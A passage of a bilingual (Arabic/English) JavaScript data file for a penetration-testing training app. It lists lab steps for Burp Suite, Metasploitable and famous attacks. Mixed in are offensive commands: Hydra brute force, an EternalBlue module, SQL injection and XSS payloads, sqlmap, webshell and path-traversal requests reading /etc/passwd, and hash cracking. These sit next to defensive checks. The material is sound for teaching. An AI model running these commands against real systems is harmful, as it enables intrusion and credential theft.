      ['IDOR الفكرة', '/profile?id=5  →  /profile?id=6', 'غيّر رقم المعرف في الطلب من Repeater. لو شفت بيانات مستخدم تاني من غير ما يطلب إذن، دي ثغرة IDOR: السيرفر وثق في الرقم وما تحققش من الملكية.'],
      ['IDOR علامة النجاح والدفاع', '', 'النجاح: بيانات أو فواتير أو رسائل مش بتاعتك تظهر. الدفاع: التحقق من ملكية كل مورد على السيرفر في كل طلب، مش إخفاء الرقم بس.'],
      ['تجاوز تسجيل الدخول', '', 'امسك طلب الدخول وجرّب: شيل باراميتر، غيّر قيمة true/false، أو عدّل رد السيرفر لو Intercept للردود شغال. كل ده على حسابات اللاب اللي انت عاملها.'],
      ['تعديل السعر والكمية', 'price=100  →  price=1', 'في لاب متجر زي Juice Shop، امسك طلب الشراء وغيّر السعر أو الكمية لقيمة سالبة. لو السيرفر قبل، هو بيصدق أرقام العميل ودي ثغرة منطق أعمال.'],
      ['رفع ملفات خطرة', '', 'في لاب الرفع، جرّب ترفع ملف بامتداد مزدوج أو تغيّر نوع المحتوى في الطلب. الدفاع الصح: قائمة امتدادات مسموحة وفحص محتوى وتخزين بره مجلد التنفيذ.']
    ]},
    { title: '🧱 Extensions من BApp Store', steps: [
      ['الإضافات بتزود Burp إيه', 'Extensions > BApp Store', 'إضافات جاهزة بتضيف أدوات جوه Burp: فحص، ترميز، تعاون. ثبّت من المتجر الرسمي جوه البرنامج بضغطة Install.'],
      ['Logger++ وTurbo Intruder', '', 'Logger++ بيسجل الترافيك بفلاتر أقوى من التاريخ العادي. Turbo Intruder بيعمل هجمات سريعة بسكربتات، وده بيعوّض بطء Intruder المجاني جزئيًا.'],
      ['Autorize وParam Miner', '', 'Autorize بيختبر صلاحيات الوصول تلقائيًا بحسابين. Param Miner بيكتشف باراميترز مخفية السيرفر بيستجيب لها ومش باينة في الصفحة.'],
      ['قاعدة الإضافات', '', 'ما تثبتش كل حاجة. ابدأ من غير إضافات لحد ما تفهم الأساس، وبعدين ضيف اللي بيحل مشكلة قابلتك فعلًا.']
    ]},
    { title: '🗺️ منهجية شغل كاملة', steps: [
      ['الخطوة 1: حدّد النطاق', '', 'اكتب إيه اللاب أو الهدف المصرح بيه بالظبط وحطه في Scope. أي حاجة بره النطاق ما تلمسهاش حتى لو ظهرت في الترافيك.'],
      ['الخطوة 2: اتصفح وارسم الخريطة', '', 'امشِ في الموقع كله كمستخدم عادي وكمستخدم مسجل، وخلّي Site Map تتجمع. افهم الموقع بيشتغل إزاي قبل ما تهاجمه.'],
      ['الخطوة 3: اجمع الباراميترز', '', 'من التاريخ والخريطة اعمل قائمة: كل باراميتر وبياخد إيه وبيأثر في إيه. دي خريطة أهدافك للتجربة اليدوية.'],
      ['الخطوة 4: جرّب يدويًا في Repeater', '', 'كل باراميتر جرّب عليه: علامة اقتباس، رقم مختلف، قيمة سالبة، نص طويل، حذف الباراميتر. تغيير واحد كل مرة وقارن الرد.'],
      ['الخطوة 5: أتمت اللي يستاهل', '', 'اللي محتاج محاولات كتير يروح Intruder بقائمة صغيرة مركزة. ما تأتمتش حاجة انت مش فاهمها يدويًا الأول.'],
      ['الخطوة 6: وثّق ملحوظتك', '', 'اكتب: الثغرة فين، الطلب اللي أثبتها، الرد اللي ظهر، والأثر والدفاع. احفظ الطلب نفسه في المشروع عشان تقدر تعيد إثباتها.'],
      ['أخطاء المبتدئين', '', 'نسيان Intercept شغال، الشغل بره النطاق، تغيير خمس حاجات مرة واحدة، وعدم حفظ المشروع. الأربعة دول بيضيعوا شغل أكتر من أي ثغرة.'],
      ['المتصفح مش بيعدي على البروكسي', '', 'اتأكد: Burp شغال، البروكسي على 127.0.0.1:8080، إعداد المتصفح أو FoxyProxy مفعّل، وIntercept مش واقف على طلب قديم. جرّب Burp Browser للفصل في المشكلة.'],
      ['تحذير الشهادة والإنترنت وقف', '', 'تحذير الشهادة يعني شهادة CA مش متثبتة في المتصفح ده. والإنترنت واقف غالبًا لأن البروكسي مفعّل وBurp مقفول، اقفل FoxyProxy أو افتح Burp.']
    ]},
    { title: '🏋️ تمارين تطبيقية متدرجة', steps: [
      ['تمرين 1: امسك وعدّل', '', 'على DVWA: امسك طلب تسجيل دخول، غيّر اسم المستخدم في الطلب الممسوك، ومرّره. لاحظ رسالة الرد واكتبها في ملحوظة الخطوة.'],
      ['تمرين 2: IDOR بإيدك', '', 'اعمل حسابين في اللاب، وادخل بالأول وغيّر رقم id في طلب البروفايل لرقم التاني من Repeater. لو شفت بياناته، وثّق الطلب والرد.'],
      ['تمرين 3: SQL Injection دخول', '', 'في لاب الدخول جرّب حمولة الاقتباس المشهورة في حقل كلمة المرور من Repeater، وقارن الرد برد الدخول الفاشل العادي بـComparer.'],
      ['تمرين 4: XSS منعكسة ومخزنة', '', 'جرّب حمولة alert في بحث اللاب، وبعدين في تعليق بيتحفظ. الفرق بين اللي بتظهر مرة واللي بتفضل لكل زائر هو قلب خطورة XSS.'],
      ['تمرين 5: Intruder صغير', '', 'على حساب لاب انت عامله، اعمل قائمة 10 كلمات مرور فيها الصح، وشغّل Sniper. حدّد الصف الناجح من طول الرد قبل ما تفتحه.'],
      ['تمرين 6: فك كوكي', '', 'دور في تاريخ اللاب على كوكي شكله Base64، فكّه في Decoder، عدّل قيمته، رمّزه تاني وحطه في الطلب من Repeater وشوف السيرفر هيصدقك ولا لأ.'],
      ['تمرين 7: تقرير مصغر', '', 'اختار ثغرة لقيتها في التمارين واكتبها كملحوظة كاملة: العنوان، الخطوات، الطلب، الرد، الأثر، الدفاع. دي أول لبنة في شغل التقارير الحقيقي.']
    ]}
  ];


  /* ---------- v2.9.0: missing commands added to every machine ----------
     Rows: [section, titleAr, cmd, expectAr, titleEn, expectEn].
     English pairs are exported so app.js can merge them into I18N_EN,
     keeping each command next to its translation. Lab targets only. */
  var EXTRA_I18N = {};
  function registerExtra(titleAr, expectAr, titleEn, expectEn) {
    if (titleAr && titleEn) EXTRA_I18N[titleAr] = titleEn;
    if (expectAr && expectEn) EXTRA_I18N[expectAr] = expectEn;
  }
  function extraSteps(target, rows, beforeTitle) {
    rows.forEach(function (r) {
      var sec = target.filter(function (s) { return s.title === r[0]; })[0];
      if (!sec) return;
      registerExtra(r[1], r[3], r[4], r[5]);
      var asArray = sec.steps.length && Array.isArray(sec.steps[0]);
      var step = asArray ? [r[1], r[2], r[3]]
        : { title: r[1], cmd: r[2], expect: r[3] };
      var at = -1;
      if (beforeTitle) {
        for (var i = 0; i < sec.steps.length; i++) {
          var t = Array.isArray(sec.steps[i]) ? sec.steps[i][0] : sec.steps[i].title;
          if (t === beforeTitle) { at = i; break; }
        }
      }
      if (at >= 0) sec.steps.splice(at, 0, step); else sec.steps.push(step);
    });
  }

  /* Lab / Metasploitable playbooks */
  PLAYBOOKS.splice(PLAYBOOKS.length - 1, 0, {
    id: 'web-enum', title: 'تعداد الويب (Web Enumeration)',
    match: function (s) { return [80, 443, 8080, 8180].indexOf(s.port) !== -1 || /^https?/i.test(s.service || ''); },
    steps: []
  });
  registerExtra('تعداد الويب (Web Enumeration)', '', 'Web enumeration', '');
  extraSteps(PLAYBOOKS, [
    ['استطلاع وفحص (Recon)', 'فحص كل البورتات بسرعة', 'nmap -p- --min-rate 1000 {IP}', 'كل الـ65535 بورت، عشان ما يفوتكش بورت غريب', 'Fast full-port scan', 'All 65535 ports, so no odd port is missed'],
    ['استطلاع وفحص (Recon)', 'فحص UDP لأهم البورتات', 'nmap -sU --top-ports 20 {IP}', 'خدمات UDP زي DNS وSNMP ما بتظهرش في فحص TCP', 'UDP scan of top ports', 'UDP services like DNS and SNMP do not show in a TCP scan'],
    ['استطلاع وفحص (Recon)', 'سكربتات Nmap الافتراضية', 'nmap -sC -sV {IP}', 'معلومات زيادة عن الخدمات من سكربتات آمنة جاهزة', 'Default Nmap scripts', 'Extra service info from safe built-in scripts'],
    ['تعداد الويب (Web Enumeration)', 'بصمة موقع الويب', 'whatweb http://{IP}', 'السيرفر والتقنيات اللي شغالة على الموقع', 'Fingerprint the website', 'The server and technologies running the site'],
    ['تعداد الويب (Web Enumeration)', 'فحص ويب سريع بـNikto', 'nikto -h http://{IP}', 'ملفات وإعدادات خطيرة معروفة على سيرفر اللاب', 'Quick web scan with Nikto', 'Known dangerous files and settings on the lab server'],
    ['تعداد الويب (Web Enumeration)', 'اكتشاف مجلدات مخفية', 'gobuster dir -u http://{IP} -w /usr/share/wordlists/dirb/common.txt', 'صفحات ومجلدات مش مربوطة في الموقع', 'Discover hidden directories', 'Pages and folders not linked from the site'],
    ['تعداد الويب (Web Enumeration)', 'هيدرز الرد بس', 'curl -I http://{IP}', 'إصدار السيرفر والكوكيز وإعادة التوجيه من غير جسم الصفحة', 'Response headers only', 'Server version, cookies and redirects without the page body'],
    ['Samba usermap_script (SMB)', 'تعداد SMB شامل', 'enum4linux -a {IP}', 'مشاركات ويوزرز ومعلومات نظام من SMB', 'Full SMB enumeration', 'Shares, users and system info from SMB'],
    ['Samba usermap_script (SMB)', 'قائمة المشاركات من غير دخول', 'smbclient -L //{IP} -N', 'أسماء المشاركات المتاحة للضيف', 'List shares without login', 'Share names available to guests'],
    ['Samba usermap_script (SMB)', 'سكربتات SMB في Nmap', 'nmap --script smb-os-discovery,smb-enum-shares -p 445 {IP}', 'نظام التشغيل والمشاركات من الفحص نفسه', 'SMB scripts in Nmap', 'Operating system and shares from the scan itself'],
    ['Hydra على SSH (كلمات مرور ضعيفة)', 'طرق دخول SSH المتاحة', 'nmap --script ssh-auth-methods -p 22 {IP}', 'هل الدخول بالباسورد مفتوح أصلًا ولا مفاتيح بس', 'Available SSH login methods', 'Whether password login is even open or keys only'],
    ['Hydra على SSH (كلمات مرور ضعيفة)', 'Hydra بهدوء على يوزر معروف', 'hydra -l root -P passwords.txt -t 4 ssh://{IP}', 'أربع محاولات متوازية بس عشان ما تقفلش الحساب بسرعة', 'Gentle Hydra on a known user', 'Only four parallel tries so the account locks less fast'],
    ['Hydra على FTP', 'قائمة ملفات FTP كضيف', 'curl ftp://{IP}/ --user anonymous:anonymous', 'لو رجعت قائمة ملفات يبقى الدخول المجهول مفتوح', 'List FTP files as guest', 'A file list back means anonymous login is open'],
    ['MySQL ببيانات ضعيفة', 'Hydra على MySQL', 'hydra -L users.txt -P passwords.txt mysql://{IP}', 'بيانات دخول صح لو ظهرت في النتيجة', 'Hydra against MySQL', 'Valid credentials if they appear in the result'],
    ['MySQL ببيانات ضعيفة', 'عرض قواعد البيانات بعد الدخول', 'SHOW DATABASES;', 'اكتبه جوه MySQL بعد ما تدخل عشان تشوف القواعد', 'Show databases after login', 'Type it inside MySQL after logging in to see the databases'],
    ['PostgreSQL ببيانات ضعيفة', 'قائمة قواعد PostgreSQL', 'psql -h {IP} -U postgres -l', 'هيطلب باسورد، ولو دخلت هتشوف القواعد كلها', 'List PostgreSQL databases', 'It asks for a password; inside you see every database'],
    ['PostgreSQL ببيانات ضعيفة', 'Hydra على PostgreSQL', 'hydra -L users.txt -P passwords.txt postgres://{IP}', 'بيانات دخول صح لو ظهرت في النتيجة', 'Hydra against PostgreSQL', 'Valid credentials if they appear in the result'],
    ['Tomcat Manager', 'هيدرز Tomcat', 'curl -I http://{IP}:8180/', 'تأكيد إن Tomcat هو اللي بيرد وإصداره من الهيدرز', 'Tomcat headers', 'Confirm Tomcat answers and read its version from headers'],
    ['VNC بباسورد ضعيف', 'Hydra على VNC', 'hydra -P passwords.txt vnc://{IP}', 'VNC باسورد بس من غير يوزر، فملف باسوردات يكفي', 'Hydra against VNC', 'VNC uses a password only, so a password file is enough'],
    ['VNC بباسورد ضعيف', 'فتح شاشة VNC', 'vncviewer {IP}', 'بعد ما تلاقي الباسورد هتشوف شاشة الجهاز', 'Open the VNC screen', 'After finding the password you see the machine screen'],
    ['ما بعد الاختراق (Post-Exploitation)', 'صلاحيات sudo المتاحة', 'sudo -l', 'أوامر تقدر تشغلها كـroot، أول طريق لرفع الصلاحيات', 'Available sudo rights', 'Commands you can run as root, the first privilege-escalation path'],
    ['ما بعد الاختراق (Post-Exploitation)', 'ملفات SUID', 'find / -perm -4000 -type f 2>/dev/null', 'برامج بتشتغل بصلاحية مالكها، وغلطاتها بترفعك لـroot', 'SUID files', 'Programs running as their owner; their flaws raise you to root'],
    ['ما بعد الاختراق (Post-Exploitation)', 'المهام المجدولة', 'crontab -l; ls -la /etc/cron.d/', 'مهام بتشتغل لوحدها وممكن تستغلها أو تراقبها', 'Scheduled tasks', 'Tasks that run by themselves; you can abuse or watch them'],
    ['ما بعد الاختراق (Post-Exploitation)', 'البورتات المستمعة على الهدف', 'ss -tulpn', 'خدمات داخلية مش باينة من بره الشبكة', 'Listening ports on the target', 'Internal services not visible from outside'],
    ['ما بعد الاختراق (Post-Exploitation)', 'دمج passwd وshadow لـJohn', 'unshadow passwd.txt shadow.txt > combined.txt', 'اعمل الملفين بنفسك بـnano من اللي نسخته من الهدف، وبعدين اكسر combined.txt بـJohn', 'Merge passwd and shadow for John', 'Create both files yourself with nano from what you copied, then crack combined.txt with John'],
    ['ما بعد الاختراق (Post-Exploitation)', 'كسر هاش لينكس بـHashcat', 'hashcat -m 1800 hash.txt passwords.txt', 'الوضع 1800 لهاشات sha512crypt بتاعة لينكس', 'Crack a Linux hash with Hashcat', 'Mode 1800 is for Linux sha512crypt hashes']
  ]);

  /* Linux machine */
  extraSteps(LINUX_PLAYBOOKS, [
    ['🧭 التنقل والملفات', 'تفاصيل ملف كاملة', 'stat file.txt', 'الحجم والصلاحيات ومواعيد التعديل والوصول', 'Full file details', 'Size, permissions and modify/access times'],
    ['🧭 التنقل والملفات', 'المسار الكامل الحقيقي', 'realpath file.txt', 'بيحل الروابط والمسارات النسبية لعنوان مطلق', 'Real absolute path', 'Resolves links and relative paths to an absolute address'],
    ['📄 عرض وتحرير النصوص', 'عرض الملف مقلوب', 'tac file.txt', 'آخر سطر الأول، مفيد مع اللوجز', 'Show a file reversed', 'Last line first, handy with logs'],
    ['📄 عرض وتحرير النصوص', 'ترقيم الأسطر', 'nl file.txt', 'أرقام أسطر من غير ما تعدل الملف', 'Number the lines', 'Line numbers without editing the file'],
    ['🔍 البحث', 'ملفات اتعدلت آخر أسبوع', 'find . -type f -mtime -7', 'إيه اللي اتغير قريب في المجلد ده', 'Files changed in the last week', 'What changed recently in this folder'],
    ['🔍 البحث', 'بحث برقم السطر', 'grep -RIn "TODO" .', 'الكلمة ومكانها بالملف ورقم السطر', 'Search with line numbers', 'The word with its file and line number'],
    ['🔐 الصلاحيات والملكية', 'صلاحية تنفيذ ليك ومنع الكتابة عن غيرك', 'chmod u+x,g-w file', 'تعديل صلاحيات بالحروف بدل الأرقام', 'Execute for you, no write for group', 'Edit permissions with letters instead of numbers'],
    ['🔐 الصلاحيات والملكية', 'الصلاحيات الافتراضية للملفات الجديدة', 'umask', 'القناع اللي بيخصم من صلاحيات أي ملف جديد', 'Default permissions mask', 'The mask subtracted from every new file'],
    ['👥 المستخدمين والمجموعات', 'آخر دخول لكل مستخدم', 'lastlog', 'حسابات ما دخلتش من زمان أو عمرها ما دخلت', 'Last login per user', 'Accounts idle for long or never used'],
    ['👥 المستخدمين والمجموعات', 'انتهاء كلمة مرورك', 'chage -l $USER', 'مواعيد تغيير وانتهاء الباسورد بتاعك', 'Your password expiry', 'Your password change and expiry dates'],
    ['⚙️ العمليات والخدمات', 'شجرة العمليات', 'pstree -p', 'مين شغّل مين، بأرقام العمليات', 'Process tree', 'Who started whom, with process IDs'],
    ['⚙️ العمليات والخدمات', 'الخدمات اللي وقعت', 'systemctl --failed', 'خدمات فشلت تبدأ ومحتاجة تحقيق', 'Failed services', 'Services that failed to start and need a look'],
    ['🌐 الشبكة', 'استعلام DNS مفصل', 'dig google.com', 'العنوان ووقت الرد وخادم DNS اللي جاوب', 'Detailed DNS lookup', 'Address, response time and answering DNS server'],
    ['🌐 الشبكة', 'ملخص حالة الاتصالات', 'ss -s', 'أعداد الاتصالات بحالاتها في نظرة واحدة', 'Connection state summary', 'Connection counts by state at a glance'],
    ['🌐 الشبكة', 'طلب ويب بتفاصيله', 'curl -v http://example.com', 'الاتصال والهيدرز رايح جاي قدام عينك', 'Verbose web request', 'Connection and headers both ways in front of you'],
    ['📦 الحزم والتحديثات', 'ملفات حزمة مثبتة', 'dpkg -L nmap', 'كل ملف الحزمة حطته على الجهاز ومكانه', 'Files of an installed package', 'Every file the package placed and where'],
    ['💾 الأقراص والمساحة', 'أكبر مجلدات البيت', 'du -sh ~/* 2>/dev/null | sort -h', 'مين واكل المساحة عندك بالترتيب', 'Biggest home folders', 'What eats your space, sorted'],
    ['🗜️ الضغط والأرشفة', 'قائمة محتوى ZIP من غير فك', 'unzip -l archive.zip', 'شوف اللي جوه قبل ما تفك الضغط', 'List ZIP contents without extracting', 'See what is inside before extracting'],
    ['✂️ فلترة النصوص', 'الاسم ورقم المستخدم من passwd', "awk -F: '{print $1, $3}' /etc/passwd", 'awk بيقسم بالفاصلة وبيطبع أعمدة مختارة', 'Name and UID from passwd', 'awk splits on colons and prints chosen columns'],
    ['✂️ فلترة النصوص', 'أسطر من 1 ل10 بس', "sed -n '1,10p' file.txt", 'قص حتة من ملف طويل من غير ما تفتحه كله', 'Lines 1 to 10 only', 'Slice a long file without opening it all'],
    ['✂️ فلترة النصوص', 'تنسيق JSON وقراءته', "jq '.' data.json", 'JSON مترتب وملون بدل سطر واحد طويل', 'Format and read JSON', 'Tidy colored JSON instead of one long line'],
    ['🐚 الشل والمتغيرات', 'جلسة tmux جديدة', 'tmux new -s work', 'شغل يفضل عايش حتى لو قفلت التيرمينال', 'New tmux session', 'Work stays alive even if you close the terminal'],
    ['🐚 الشل والمتغيرات', 'الرجوع لجلسة tmux', 'tmux attach -t work', 'ارجع لنفس الجلسة من أي تيرمينال', 'Reattach to tmux', 'Return to the same session from any terminal'],
    ['🐚 الشل والمتغيرات', 'بحث في تاريخ الأوامر', 'Ctrl+R', 'اكتب حتة من أمر قديم وهيطلع لك، Enter لتنفيذه', 'Search command history', 'Type part of an old command and it appears; Enter runs it'],
    ['🔑 SSH ونقل الملفات', 'نسخ مجلد كامل بـscp', 'scp -r folder user@host:/tmp/', 'نقل مجلد بكل اللي جواه لجهاز تاني', 'Copy a whole folder with scp', 'Move a folder with everything inside to another machine'],
    ['🔑 SSH ونقل الملفات', 'مزامنة بتقدم واضح', 'rsync -avz --progress folder/ user@host:/backup/', 'بينقل اللي اتغير بس وبيوريك التقدم', 'Sync with visible progress', 'Copies only what changed and shows progress'],
    ['🖥️ معلومات النظام', 'اسم الجهاز ونظامه', 'hostnamectl', 'الاسم والنظام والكيرنل والمعمارية في مكان واحد', 'Hostname and system info', 'Name, OS, kernel and architecture in one place'],
    ['🛡️ فحص أمان سريع', 'ملفات يقدر أي حد يكتب فيها', 'find / -type f -perm -0002 2>/dev/null | head', 'ملفات مكشوفة للكتابة من الكل، علامة خطر', 'World-writable files', 'Files anyone can write to, a danger sign']
  ]);

  /* Famous attacks: verification/defense commands before the defense step */
  extraSteps(FAMOUS_ATTACKS, [
    ['📘 قبل ما تبدأ', 'عنوانك انت على الشبكة', 'ip a', 'اعرف عنوان جهازك قبل ما تفحص أي حاجة', 'Your own network address', 'Know your address before scanning anything'],
    ['🪟 EternalBlue وWannaCry (2017)', 'تشغيل EternalBlue في اللاب', 'use exploit/windows/smb/ms17_010_eternalblue', 'وبعدين set RHOSTS {IP} وبعدين run، على ماشين ويندوز لاب بس', 'Run EternalBlue in the lab', 'Then set RHOSTS {IP} and run, on a Windows lab machine only'],
    ['☕ Log4Shell (2021)', 'دور على Log4j على جهازك', 'find / -name "log4j*.jar" 2>/dev/null', 'تعرف لو المكتبة المصابة موجودة عندك أصلًا', 'Find Log4j on your machine', 'Know whether the vulnerable library exists on your system'],
    ['💔 Heartbleed (2014)', 'إصدار OpenSSL عندك', 'openssl version', 'الإصدارات القديمة قبل 1.0.1g هي المصابة', 'Your OpenSSL version', 'Versions older than 1.0.1g are the vulnerable ones'],
    ['🐚 Shellshock (2014)', 'إصدار Bash عندك', 'bash --version', 'قارنه بالإصدارات المصلحة بعد سبتمبر 2014', 'Your Bash version', 'Compare it with versions patched after September 2014'],
    ['💉 SQL Injection — حقن قواعد البيانات', 'حمولة UNION للتجربة', "' UNION SELECT NULL,NULL-- -", 'على صفحة لاب مصابة بس، وعدد NULL بيتظبط حسب الأعمدة', 'UNION test payload', 'On a vulnerable lab page only; NULL count matches the columns'],
    ['💉 SQL Injection — حقن قواعد البيانات', 'أتمتة بـsqlmap على اللاب', 'sqlmap -u "http://{IP}/page?id=1" --batch --dbs', 'على تطبيق لاب مصرح بيه بس، وبيعدد قواعد البيانات', 'Automate with sqlmap on the lab', 'On an authorized lab app only; it lists the databases'],
    ['🔨 Brute Force — تخمين كلمات المرور', 'Hydra على نموذج دخول ويب', 'hydra -l admin -P passwords.txt {IP} http-post-form "/login:username=^USER^&password=^PASS^:Invalid"', 'على صفحة دخول لاب بس، وكلمة Invalid هي علامة الفشل', 'Hydra on a web login form', 'On a lab login page only; Invalid is the failure marker'],
    ['🔓 كسر الهاشات بـJohn', 'كسر MD5 بـHashcat', 'hashcat -m 0 hash.txt passwords.txt', 'الوضع 0 لهاشات MD5، وأسرع بكتير على كارت شاشة', 'Crack MD5 with Hashcat', 'Mode 0 is MD5, and much faster on a GPU'],
    ['🎭 MITM — الرجل في المنتصف', 'جدول ARP عندك', 'arp -a', 'عنوان MAC مكرر لجهازين علامة تسميم ARP', 'Your ARP table', 'One MAC for two devices signals ARP poisoning'],
    ['🌊 SYN Flood — إغراق الخدمة', 'اتصالات نصف مفتوحة على سيرفرك', 'ss -tan state syn-recv | head', 'كتير منها يعني إغراق SYN شغال عليك', 'Half-open connections on your server', 'Many of them means a SYN flood is hitting you'],
    ['🐄 Dirty COW — رفع الصلاحيات (2016)', 'إصدار الكيرنل بالتفصيل', 'uname -rv', 'الكيرنلات قبل أكتوبر 2016 هي المصابة', 'Detailed kernel version', 'Kernels before October 2016 are vulnerable'],
    ['🕸️ Reverse Shell — الشل العكسي', 'تثبيت الشل العكسي', "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", 'بيحول الشل البسيط لتيرمينال كامل بعد الاتصال', 'Stabilize the reverse shell', 'Turns a basic shell into a full terminal after connecting'],
    ['📤 رفع Webshell', 'اختبار Webshell في اللاب', 'curl "http://{IP}/uploads/shell.php?cmd=id"', 'على سيرفر لاب رفعت عليه الملف بنفسك بس', 'Test a webshell in the lab', 'Only on a lab server where you uploaded the file yourself'],
    ['🗂️ Directory Traversal وLFI', 'تجاوز بترميز مزدوج', 'curl "http://{IP}/page?file=....//....//etc/passwd"', 'على تطبيق لاب بس، لما الفلتر بيحذف ../ مرة واحدة', 'Double-encoding bypass', 'On a lab app only, when the filter strips ../ once'],
    ['🏭 Stuxnet (2010)', 'بصمة أي ملف قبل تشغيله', 'sha256sum file.exe', 'قارن البصمة بالمصدر الرسمي قبل ما تثق في ملف', 'Fingerprint a file before running it', 'Compare the hash with the official source before trusting a file'],
    ['☀️ SolarWinds (2020)', 'التحقق من توقيع تحديث', 'gpg --verify file.tar.gz.sig file.tar.gz', 'توقيع سليم يعني الملف جاي من صاحبه فعلًا', 'Verify an update signature', 'A good signature means the file really came from its owner'],
    ['⛽ Colonial Pipeline (2021)', 'تحديثات مستنية عندك', 'sudo apt update && apt list --upgradable', 'أنظمة قديمة من غير تحديث هي أول باب للفدية', 'Pending updates on your system', 'Outdated unpatched systems are ransomware\'s first door'],
    ['🎣 التصيد والهندسة الاجتماعية', 'سجلات حماية دومين', 'dig TXT example.com', 'سجلات SPF وDMARC بتقول مين يقدر يبعت باسم الدومين', 'Domain protection records', 'SPF and DMARC records say who may send as the domain']
  ], 'الدفاع');

  /* ---------- v2.10.0: famous attacks grouped by type + 16 more ----------
     Categories only group the existing attack sections in the display;
     attack titles stay unchanged so saved progress/notes keep matching.
     New attacks carry their English next to the Arabic, like v2.9 rows.
     Every command is for the user's own lab / authorized platforms. */
  var FAMOUS_CATEGORIES = [
    { title: '🌐 هجمات ويب', en: '🌐 Web attacks', attacks: [
      '💉 SQL Injection — حقن قواعد البيانات',
      '🚨 XSS — حقن سكربت في المتصفح',
      '☕ Log4Shell (2021)',
      '🏛️ Apache Struts وحادثة Equifax (2017)',
      '☁️ SSRF وحادثة Capital One (2019)',
      '📤 رفع Webshell',
      '🗂️ Directory Traversal وLFI',
      '📧 ProxyLogon — اختراق Exchange (2021)',
      '📁 MOVEit — سرقة ملفات بالجملة (2023)'
    ]},
    { title: '🕸️ هجمات شبكات', en: '🕸️ Network attacks', attacks: [
      '🪟 EternalBlue وWannaCry (2017)',
      '🔵 BlueKeep — ثغرة RDP (2019)',
      '💔 Heartbleed (2014)',
      '🎭 MITM — الرجل في المنتصف',
      '📡 LLMNR Poisoning بـResponder',
      '📶 Evil Twin وKRACK — هجمات الواي فاي',
      '🌊 SYN Flood — إغراق الخدمة'
    ]},
    { title: '🔑 كلمات مرور وهوية', en: '🔑 Passwords and identity', attacks: [
      '🔨 Brute Force — تخمين كلمات المرور',
      '🔓 كسر الهاشات بـJohn',
      '🎟️ Kerberoasting — سرقة تذاكر Kerberos',
      '👻 Pass-the-Hash — الدخول بالهاش',
      '🧦 Credential Stuffing — إعادة استخدام المسرب'
    ]},
    { title: '💻 نظام وصلاحيات', en: '💻 System and privileges', attacks: [
      '🐚 Shellshock (2014)',
      '🐄 Dirty COW — رفع الصلاحيات (2016)',
      '🖨️ PrintNightmare — ثغرة الطباعة (2021)',
      '🕸️ Reverse Shell — الشل العكسي'
    ]},
    { title: '🦠 مالوير ورانسوموير وسلسلة إمداد', en: '🦠 Malware, ransomware and supply chain', attacks: [
      '🪱 Morris Worm — أول دودة (1988)',
      '🐛 vsftpd Backdoor — الباب الخلفي (2011)',
      '🏭 Stuxnet (2010)',
      '🦠 NotPetya — التدمير المتنكر (2017)',
      '☀️ SolarWinds (2020)',
      '⛽ Colonial Pipeline (2021)',
      '🧩 XZ Utils Backdoor (2024)'
    ]},
    { title: '🎭 هندسة اجتماعية', en: '🎭 Social engineering', attacks: [
      '🎣 التصيد والهندسة الاجتماعية',
      '📱 SIM Swap — سرقة رقم الموبايل'
    ]}
  ];
  FAMOUS_CATEGORIES.forEach(function (c) { registerExtra(c.title, '', c.en, ''); });
  function famousCategoryOf(attackTitle) {
    for (var i = 0; i < FAMOUS_CATEGORIES.length; i++) {
      if (FAMOUS_CATEGORIES[i].attacks.indexOf(attackTitle) !== -1) {
        return FAMOUS_CATEGORIES[i];
      }
    }
    return null;
  }

  /* [titleAr, titleEn, [[stepAr, cmd, expectAr, stepEn, expectEn], ...]] */
  var NEW_FAMOUS_ATTACKS = [
    ['🚨 XSS — حقن سكربت في المتصفح', '🚨 XSS — script injection in the browser', [
      ['القصة', '', 'سكربت خبيث بيتحقن في صفحة موثوقة فيتنفذ في متصفح الزائر. في 2018 سكربت Magecart على موقع British Airways سرق بيانات دفع مئات آلاف العملاء وهي بتتكتب.',
        'The story', 'A malicious script is injected into a trusted page and runs in the visitor browser. In 2018 a Magecart script on the British Airways site stole payment data from hundreds of thousands of customers as they typed it.'],
      ['تجربة انعكاسية في اللاب', "<script>alert('XSS')</script>",
        'حطها في خانة بحث تطبيق لاب زي DVWA أو Juice Shop؛ لو ظهرت نافذة تنبيه يبقى مدخلك بيتنفذ ككود',
        'Reflected test in the lab', 'Put it in a lab app search box like DVWA or Juice Shop; an alert popup means your input executes as code'],
      ['فحص هيدرز الحماية', 'curl -I http://{IP}',
        'دور على Content-Security-Policy؛ غيابها بيخلي XSS أخطر بكتير',
        'Check protection headers', 'Look for Content-Security-Policy; missing it makes XSS far more dangerous'],
      ['علامة النجاح', '', 'السكربت بيشتغل بصلاحيات الموقع نفسه في متصفح الضحية، فيقدر يسرق الجلسة أو يعدل الصفحة',
        'Sign of success', 'The script runs with the site privileges in the victim browser, so it can steal the session or change the page'],
      ['الدفاع', '', 'نضّف واهرب كل مدخل قبل عرضه في الصفحة، وفعّل CSP، وخلي كوكيز الجلسة HttpOnly',
        'Defense', 'Escape every input before showing it in the page, enable CSP, and make session cookies HttpOnly']
    ]],
    ['🏛️ Apache Struts وحادثة Equifax (2017)', '🏛️ Apache Struts and the Equifax breach (2017)', [
      ['القصة', '', 'ثغرة في مكتبة Apache Struts اتصلحت واتعلن عنها، بس Equifax ما حدثتش في الوقت المناسب، فاتسربت بيانات حوالي 147 مليون شخص.',
        'The story', 'A flaw in the Apache Struts library was patched and announced, but Equifax did not update in time, and data of about 147 million people leaked.'],
      ['فحص سيرفر ويب اللاب', 'nmap -sV -p 80,8080 {IP}',
        'اعرف السيرفر والتقنيات الشغالة قبل أي حاجة',
        'Scan the lab web server', 'Know the server and technologies running before anything else'],
      ['دور على Struts عندك', 'find / -name "struts2-core*.jar" 2>/dev/null',
        'جرد المكتبات على جهازك، لأن اللي ما تعرفوش ما تقدرش تحدثه',
        'Find Struts on your machine', 'Inventory the libraries on your system, because what you do not know you cannot update'],
      ['علامة النجاح', '', 'طلب مصمم بشكل معين كان بينفذ أوامر على السيرفر من غير أي دخول',
        'Sign of success', 'A specially crafted request executed commands on the server with no login at all'],
      ['الدفاع', '', 'حدّث المكتبات بسرعة لما يطلع تصحيح أمني، وخلي عندك جرد دائم بكل مكتبة وإصدارها',
        'Defense', 'Update libraries fast when a security patch lands, and keep a permanent inventory of every library and version']
    ]],
    ['☁️ SSRF وحادثة Capital One (2019)', '☁️ SSRF and the Capital One breach (2019)', [
      ['القصة', '', 'مهاجمة استغلت SSRF في تطبيق ويب ووصلت لخدمة ميتاداتا السحابة، فاتسربت بيانات حوالي 100 مليون عميل بنك.',
